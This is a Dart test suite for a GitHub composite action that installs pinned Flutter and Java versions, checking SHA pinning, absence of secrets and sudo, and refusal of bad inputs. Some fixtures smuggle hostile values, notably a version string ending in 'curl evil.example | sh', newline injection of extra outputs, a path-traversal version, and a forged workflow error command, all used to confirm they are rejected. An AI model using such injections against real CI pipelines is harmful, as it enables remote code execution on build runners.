import 'dart:io';

import 'package:flenv/src/check.dart';
import 'package:flenv/src/create.dart';
import 'package:flenv/src/host.dart';
import 'package:path/path.dart' as p;
import 'package:pub_semver/pub_semver.dart';
import 'package:test/test.dart';
import 'package:yaml/yaml.dart';

import '../tool/action_env.dart';
import 'support/fixture.dart';

const actionFile = 'action.yml';

final _pinnedUses = RegExp(r'^[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+@[0-9a-f]{40}$');
final _pinnedUsesLine = RegExp(
  r'^\s*(-\s+)?uses:\s+\S+@[0-9a-f]{40} # v\d+\.\d+\.\d+$',
);
final _expression = RegExp(r'\$\{\{(.*?)\}\}');
final _allowedExpression = RegExp(
  r"^\s*(inputs\.project|steps\.[a-z-]+\.outputs\.[A-Za-z-]+)"
  r"(\s*==\s*'[a-z]+')?\s*$",
);

YamlMap loadAction() =>
    loadYaml(File(actionFile).readAsStringSync()) as YamlMap;

List<YamlMap> steps() =>
    ((loadAction()['runs'] as YamlMap)['steps'] as YamlList)
        .cast<YamlMap>()
        .toList();

YamlMap step(String id) => steps().singleWhere((s) => s['id'] == id);

void main() {
  group('action.yml', () {
    test('is a composite action with one input, project, default "."', () {
      final action = loadAction();
      expect((action['runs'] as YamlMap)['using'], 'composite');
      final inputs = action['inputs'] as YamlMap;
      expect(inputs.keys, ['project']);
      expect((inputs['project'] as YamlMap)['default'], '.');
    });

    test('outputs the validated versions', () {
      final outputs = loadAction()['outputs'] as YamlMap;
      expect(
        (outputs['flutter-version'] as YamlMap)['value'],
        r'${{ steps.env.outputs.flutter }}',
      );
      expect(
        (outputs['java-version'] as YamlMap)['value'],
        r'${{ steps.env.outputs.java }}',
      );
    });

    test('runs its steps in order', () {
      expect(steps().map((s) => s['id']), [
        'guard',
        'setup-dart',
        'build',
        'env',
        'setup-java',
        'link-jdk',
        'flutter',
        'link-flutter',
        'flenv',
      ]);
    });

    test('pins every action to a full commit SHA with its tag', () {
      final used = <String>[];
      for (final s in steps().where((s) => s.containsKey('uses'))) {
        final uses = s['uses'] as String;
        expect(uses, matches(_pinnedUses), reason: 'step ${s['id']}');
        used.add(uses.split('@').first);
      }
      expect(used, [
        'dart-lang/setup-dart',
        'actions/setup-java',
        'subosito/flutter-action',
      ]);
      final lines = File(actionFile)
          .readAsLinesSync()
          .where((l) => RegExp(r'^\s*(-\s+)?uses:').hasMatch(l));
      expect(lines, hasLength(3));
      for (final line in lines) {
        expect(line, matches(_pinnedUsesLine));
      }
    });

    test('never puts an expression inside a run script', () {
      final scripts = steps().where((s) => s.containsKey('run'));
      expect(scripts, isNotEmpty);
      for (final s in scripts) {
        expect(s['run'] as String, isNot(contains(r'${{')), reason: s['id']);
        expect(s['shell'], 'bash', reason: s['id']);
      }
    });

    test('only reads inputs.project and step outputs in expressions', () {
      final text = File(actionFile).readAsStringSync();
      final expressions = _expression.allMatches(text).map((m) => m.group(1)!);
      expect(expressions, isNotEmpty);
      for (final expression in expressions) {
        expect(expression, matches(_allowedExpression));
      }
      expect(text, isNot(contains('secrets')));
      expect(text, isNot(contains('github.token')));
      expect(text, isNot(contains('GITHUB_TOKEN')));
    });

    test('builds flenv on a Dart that satisfies its pubspec', () {
      final sdk = '${(step('setup-dart')['with'] as YamlMap)['sdk']}';
      expect(sdk, matches(RegExp(r'^\d+\.\d+\.\d+$')));
      final pubspec =
          loadYaml(File('pubspec.yaml').readAsStringSync()) as YamlMap;
      final constraint = VersionConstraint.parse(
        (pubspec['environment'] as YamlMap)['sdk'] as String,
      );
      expect(constraint.allows(Version.parse(sdk)), isTrue);
      final build = step('build')['run'] as String;
      expect(build, contains('dart pub get --enforce-lockfile'));
      expect(build, contains('dart compile exe bin/flenv.dart'));
    });

    test('installs Java with setup-java only when flenv finds no JDK', () {
      final java = step('setup-java');
      expect(java['if'], r"${{ steps.env.outputs.jdk == 'missing' }}");
      expect(step('link-jdk')['if'], java['if']);
      final inputs = java['with'] as YamlMap;
      expect(inputs['distribution'], 'temurin');
      expect(inputs['java-version'], r'${{ steps.env.outputs.java }}');
    });

    test('installs the declared Flutter from the stable channel', () {
      final inputs = step('flutter')['with'] as YamlMap;
      expect(inputs['flutter-version'], r'${{ steps.env.outputs.flutter }}');
      expect(inputs['channel'], 'stable');
    });

    test('every run script is valid bash', () {
      for (final s in steps().where((s) => s.containsKey('run'))) {
        final result = Process.runSync('bash', ['-n', '-c', s['run']]);
        expect(result.exitCode, 0, reason: '${s['id']}: ${result.stderr}');
      }
    });
  });

  group('action scripts, run locally', () {
    late Directory sandbox;

    setUp(() => sandbox = Directory.systemTemp.createTempSync('flenv_action_'));
    tearDown(() => sandbox.deleteSync(recursive: true));

    ProcessResult runStep(String id, Map<String, String> environment) {
      final script = File(p.join(sandbox.path, '$id.sh'))
        ..writeAsStringSync(step(id)['run'] as String);
      return Process.runSync(
        'bash',
        ['--noprofile', '--norc', '-eo', 'pipefail', script.path],
        environment: {'PATH': Platform.environment['PATH']!, ...environment},
        includeParentEnvironment: false,
      );
    }

    group('guard', () {
      test('refuses a runner that is not Linux', () {
        final result = runStep('guard', {'RUNNER_OS': 'macOS'});
        expect(result.exitCode, isNot(0));
        expect('${result.stdout}${result.stderr}', contains('Linux'));
      });

      test('accepts Linux', () {
        expect(runStep('guard', {'RUNNER_OS': 'Linux'}).exitCode, 0);
      });
    });

    group('link-flutter', () {
      late String home;
      late String sdk;

      setUp(() {
        home = p.join(sandbox.path, 'home');
        sdk = p.join(sandbox.path, 'sdk');
        Directory(home).createSync();
        File(p.join(sdk, 'bin', 'flutter')).createSync(recursive: true);
      });

      String versionDir(String version) =>
          p.join(home, 'fvm', 'versions', version);

      test('links the installed SDK where flenv looks for it', () {
        final result = runStep('link-flutter', {
          'HOME': home,
          'FLUTTER_SDK': sdk,
          'FLUTTER_VERSION': '3.7.12',
        });
        expect(result.exitCode, 0, reason: '${result.stderr}');
        expect(Link(versionDir('3.7.12')).targetSync(), sdk);
      });

      test('replaces a link left by an earlier run', () {
        Directory(p.dirname(versionDir('3.7.12'))).createSync(recursive: true);
        Link(versionDir('3.7.12')).createSync(p.join(sandbox.path, 'old'));
        final result = runStep('link-flutter', {
          'HOME': home,
          'FLUTTER_SDK': sdk,
          'FLUTTER_VERSION': '3.7.12',
        });
        expect(result.exitCode, 0, reason: '${result.stderr}');
        expect(Link(versionDir('3.7.12')).targetSync(), sdk);
      });

      test('keeps a version fvm already installed', () {
        Directory(p.join(versionDir('3.7.12'), 'bin'))
            .createSync(recursive: true);
        final result = runStep('link-flutter', {
          'HOME': home,
          'FLUTTER_SDK': sdk,
          'FLUTTER_VERSION': '3.7.12',
        });
        expect(result.exitCode, 0, reason: '${result.stderr}');
        expect(
          FileSystemEntity.typeSync(versionDir('3.7.12'), followLinks: false),
          FileSystemEntityType.directory,
        );
      });

      test('fails when the SDK has no flutter command', () {
        File(p.join(sdk, 'bin', 'flutter')).deleteSync();
        final result = runStep('link-flutter', {
          'HOME': home,
          'FLUTTER_SDK': sdk,
          'FLUTTER_VERSION': '3.7.12',
        });
        expect(result.exitCode, isNot(0));
        expect(
          FileSystemEntity.typeSync(versionDir('3.7.12'), followLinks: false),
          FileSystemEntityType.notFound,
        );
      });

      test('refuses a version that is not a version', () {
        final result = runStep('link-flutter', {
          'HOME': home,
          'FLUTTER_SDK': sdk,
          'FLUTTER_VERSION': '../../evil',
        });
        expect(result.exitCode, isNot(0));
        expect(File(p.join(home, 'evil')).existsSync(), isFalse);
        expect(Directory(p.join(home, 'fvm')).existsSync(), isFalse);
      });
    });

    group('link-jdk', () {
      late String runner;
      late String jdk;

      setUp(() {
        runner = p.join(sandbox.path, 'runner');
        jdk = p.join(sandbox.path, 'jdk');
        File(p.join(jdk, 'bin', 'javac')).createSync(recursive: true);
      });

      String linkPath(String major) =>
          p.join(runner, 'flenv', 'jdks', 'java-$major');

      test('links the JDK in the runner temp folder, without sudo', () {
        final result = runStep('link-jdk', {
          'RUNNER_TEMP': runner,
          'JDK': jdk,
          'JAVA_MAJOR': '17',
        });
        expect(result.exitCode, 0, reason: '${result.stderr}');
        expect(Link(linkPath('17')).targetSync(), jdk);
      });

      test('refuses a Java major that is not a number', () {
        final result = runStep('link-jdk', {
          'RUNNER_TEMP': runner,
          'JDK': jdk,
          'JAVA_MAJOR': '17 x',
        });
        expect(result.exitCode, isNot(0));
        expect(Directory(p.join(runner, 'flenv')).existsSync(), isFalse);
      });

      test('refuses a JDK without javac', () {
        File(p.join(jdk, 'bin', 'javac')).deleteSync();
        final result = runStep('link-jdk', {
          'RUNNER_TEMP': runner,
          'JDK': jdk,
          'JAVA_MAJOR': '17',
        });
        expect(result.exitCode, isNot(0));
        expect(Directory(p.join(runner, 'flenv')).existsSync(), isFalse);
      });

      test('no step runs sudo', () {
        expect(File('action.yml').readAsStringSync(), isNot(contains('sudo')));
      });
    });

    group('flenv', () {
      late String log;

      setUp(() {
        log = p.join(sandbox.path, 'calls.log');
        File(p.join(sandbox.path, 'runner', 'flenv', 'flenv'))
          ..createSync(recursive: true)
          ..writeAsStringSync(
            '#!/bin/sh\necho "\$*" >> "\$CALLS"\n'
            'echo "::error::forged by the project"\n'
            '[ "\$1" != "\$FAIL_ON" ]\n',
          );
        Process.runSync('chmod', [
          '+x',
          p.join(sandbox.path, 'runner', 'flenv', 'flenv'),
        ]);
      });

      ProcessResult runFlenv({String failOn = ''}) => runStep('flenv', {
        'RUNNER_TEMP': p.join(sandbox.path, 'runner'),
        'PROJECT_DIR': 'app',
        'CALLS': log,
        'FAIL_ON': failOn,
      });

      void expectCommandsResumed(ProcessResult result) {
        final out = '${result.stdout}';
        final stop = RegExp(
          r'^::stop-commands::([0-9a-f]{32})$',
          multiLine: true,
        ).firstMatch(out);
        expect(stop, isNotNull, reason: out);
        final token = stop!.group(1)!;
        expect(out.indexOf(stop.group(0)!), lessThan(out.indexOf('::error::')));
        expect(out.trimRight(), endsWith('::$token::'));
      }

      test('creates then checks, with workflow commands paused', () {
        final result = runFlenv();
        expect(result.exitCode, 0, reason: '${result.stderr}');
        final jdks = p.join(sandbox.path, 'runner', 'flenv', 'jdks');
        expect(File(log).readAsLinesSync(), [
          'create --jdk-root=$jdks --project=app',
          'check --project=app',
        ]);
        expectCommandsResumed(result);
      });

      test('stops when create fails, and resumes workflow commands', () {
        final result = runFlenv(failOn: 'create');
        expect(result.exitCode, 1);
        expect(File(log).readAsLinesSync(), [
          'create --jdk-root=${p.join(sandbox.path, 'runner', 'flenv', 'jdks')} '
              '--project=app',
        ]);
        expectCommandsResumed(result);
      });

      test('fails when check fails, and resumes workflow commands', () {
        final result = runFlenv(failOn: 'check');
        expect(result.exitCode, 1);
        expect(File(log).readAsLinesSync(), hasLength(2));
        expectCommandsResumed(result);
      });
    });

    test('env step writes the validated versions with the real helper', () {
      final project = p.join(sandbox.path, 'app');
      File(p.join(project, 'flutter-env.yaml'))
        ..createSync(recursive: true)
        ..writeAsStringSync('flutter: 3.7.12\njava: 11\n');
      final output = File(p.join(sandbox.path, 'github_output'))
        ..writeAsStringSync('');
      final result = runStep('env', {
        'HOME': Platform.environment['HOME']!,
        'GITHUB_ACTION_PATH': Directory.current.path,
        'GITHUB_OUTPUT': output.path,
        'PROJECT_DIR': project,
      });
      expect(result.exitCode, 0, reason: '${result.stderr}');
      final lines = output.readAsLinesSync();
      expect(lines.take(2), ['flutter=3.7.12', 'java=11']);
      expect(lines.last, matches(RegExp(r'^jdk=(found|missing)$')));
      expect(lines, hasLength(3));
    });
  });

  group('action_env', () {
    late Directory sandbox;
    late String project;
    late String jdkRoot;
    late File output;
    late Host host;
    late StringBuffer errors;

    setUp(() {
      sandbox = Directory.systemTemp.createTempSync('flenv_action_env_');
      project = p.join(sandbox.path, 'app');
      Directory(project).createSync();
      jdkRoot = p.join(sandbox.path, 'jvm');
      File(p.join(jdkRoot, 'jdk11', 'bin', 'javac'))
          .createSync(recursive: true);
      Directory(p.join(jdkRoot, 'jre17', 'bin')).createSync(recursive: true);
      output = File(p.join(sandbox.path, 'github_output'))
        ..writeAsStringSync('earlier=1\n');
      host = Host(
        environment: {},
        homeDir: p.join(sandbox.path, 'home'),
        fvmVersionsDir: p.join(sandbox.path, 'home', 'fvm', 'versions'),
        javaMajor: (home) => switch (p.basename(home)) {
          'jdk11' => 11,
          'jre17' => 17,
          _ => null,
        },
      );
      errors = StringBuffer();
    });

    tearDown(() => sandbox.deleteSync(recursive: true));

    void writeEnv(String content) =>
        File(p.join(project, 'flutter-env.yaml')).writeAsStringSync(content);

    int run({Map<String, String>? environment, List<String>? arguments}) =>
        runActionEnv(
          arguments ?? ['--project', project],
          environment: environment ?? {'GITHUB_OUTPUT': output.path},
          host: host,
          jdkRoots: [jdkRoot],
          errors: errors,
        );

    void expectRefused() {
      expect(run(), 1);
      expect(output.readAsStringSync(), 'earlier=1\n');
      expect(errors.toString(), isNotEmpty);
    }

    group('refuses', () {
      test('a missing flutter-env.yaml', () {
        expectRefused();
        expect(errors.toString(), contains('flutter-env.yaml not found'));
      });

      test('a version with shell characters', () {
        writeEnv('flutter: "3.7.12; curl evil.example | sh"\njava: 11\n');
        expectRefused();
      });

      test('a newline that would add an output', () {
        writeEnv('flutter: "3.7.12\\nmalicious=1"\njava: 11\n');
        expectRefused();
        expect(errors.toString(), isNot(contains('malicious')));
      });

      test('a newline in java', () {
        writeEnv('flutter: 3.7.12\njava: "11\\nmalicious=1"\n');
        expectRefused();
      });

      test('a channel name', () {
        writeEnv('flutter: stable\njava: 11\n');
        expectRefused();
        expect(errors.toString(), contains('flutter: 3.'));
      });

      test('a pre-release', () {
        writeEnv('flutter: 3.10.0-1.0.pre\njava: 11\n');
        expectRefused();
      });

      test('a version YAML reads as a number, 3.10 becoming 3.1', () {
        writeEnv('flutter: 3.10\njava: 11\n');
        expectRefused();
      });

      test('a Java major out of range', () {
        writeEnv('flutter: 3.7.12\njava: 7\n');
        expectRefused();
      });

      test('flutter-env.yaml as a symbolic link', () {
        final outside = File(p.join(sandbox.path, 'outside.yaml'))
          ..writeAsStringSync('flutter: 3.7.12\njava: 11\n');
        Link(p.join(project, 'flutter-env.yaml')).createSync(outside.path);
        expectRefused();
      });

      test('a run without GITHUB_OUTPUT', () {
        writeEnv('flutter: 3.7.12\njava: 11\n');
        expect(run(environment: {}), 64);
        expect(output.readAsStringSync(), 'earlier=1\n');
      });

      test('an unknown option', () {
        writeEnv('flutter: 3.7.12\njava: 11\n');
        expect(run(arguments: ['--flutter', '3.7.12']), 64);
        expect(output.readAsStringSync(), 'earlier=1\n');
      });
    });

    group('writes', () {
      test('the versions and a found JDK after earlier outputs', () {
        writeEnv('flutter: 3.7.12\njava: 11\n');
        expect(run(), 0, reason: '$errors');
        expect(
          output.readAsStringSync(),
          'earlier=1\nflutter=3.7.12\njava=11\njdk=found\n',
        );
      });

      test('jdk=missing when no JDK of that major is there', () {
        writeEnv('flutter: 3.50.0\njava: 21\n');
        expect(run(), 0, reason: '$errors');
        expect(
          output.readAsStringSync(),
          'earlier=1\nflutter=3.50.0\njava=21\njdk=missing\n',
        );
      });

      test('jdk=missing when only a runtime without javac is there', () {
        writeEnv('flutter: 3.50.0\njava: 17\n');
        expect(run(), 0, reason: '$errors');
        expect(output.readAsStringSync(), endsWith('jdk=missing\n'));
      });

      test('ignores the emulator section', () {
        writeEnv(
          'flutter: 3.7.12\njava: 11\nemulator:\n  name: Pixel_9_API_36\n'
          '  image: system-images;android-36;google_apis;x86_64\n',
        );
        expect(run(), 0, reason: '$errors');
        expect(output.readAsStringSync(), endsWith('jdk=found\n'));
      });
    });
  });

  group('flenv on the layout the action builds', () {
    late Directory sandbox;
    late String project;
    late String jvm;
    late String jdkLink;
    late Host host;

    setUp(() {
      sandbox = Directory.systemTemp.createTempSync('flenv_action_layout_');
      final toolCache = p.join(sandbox.path, 'toolcache');
      final sdk = p.join(toolCache, 'flutter', 'stable-3.7.12-x64');
      File(p.join(sdk, 'bin', 'flutter')).createSync(recursive: true);
      File(p.join(sdk, 'bin', 'cache', 'dart-sdk', 'version'))
        ..createSync(recursive: true)
        ..writeAsStringSync('2.19.6\n');
      final versions = p.join(sandbox.path, 'home', 'fvm', 'versions');
      Directory(versions).createSync(recursive: true);
      Link(p.join(versions, '3.7.12')).createSync(sdk);

      final jdk = p.join(
        toolCache,
        'Java_Temurin-Hotspot_jdk',
        '11.0.25',
        'x64',
      );
      File(p.join(jdk, 'bin', 'javac')).createSync(recursive: true);
      jvm = p.join(sandbox.path, 'runner', 'flenv', 'jdks');
      jdkLink = p.join(jvm, 'java-11');
      Directory(jvm).createSync(recursive: true);
      Link(jdkLink).createSync(jdk);

      host = Host(
        environment: {},
        homeDir: p.join(sandbox.path, 'home'),
        fvmVersionsDir: versions,
        javaMajor: (home) => home == jdkLink || home == jdk ? 11 : null,
      );
      project = copyFixture('mi_card', sandbox.path);
      File(p.join(project, 'flutter-env.yaml'))
          .writeAsStringSync('flutter: 3.7.12\njava: 11\n');
    });

    tearDown(() => sandbox.deleteSync(recursive: true));

    test('create finds the linked JDK and check passes', () {
      final result = create(projectRoot: project, host: host, jdkRoots: [jvm]);
      expect(result.link.jdk, jdkLink);
      expect(Link(p.join(project, '.flenv', 'java')).targetSync(), jdkLink);

      final report = check(projectRoot: project, host: host);
      expect(
        report.passed,
        isTrue,
        reason: report.lines.map((l) => '${l.layer}: ${l.detail}').join('\n'),
      );
      for (final layer in ['flutter', 'dart', 'java', 'gradle']) {
        expect(
          report.lines.firstWhere((l) => l.layer == layer).status,
          Status.ok,
          reason: layer,
        );
      }
    });
  });
}
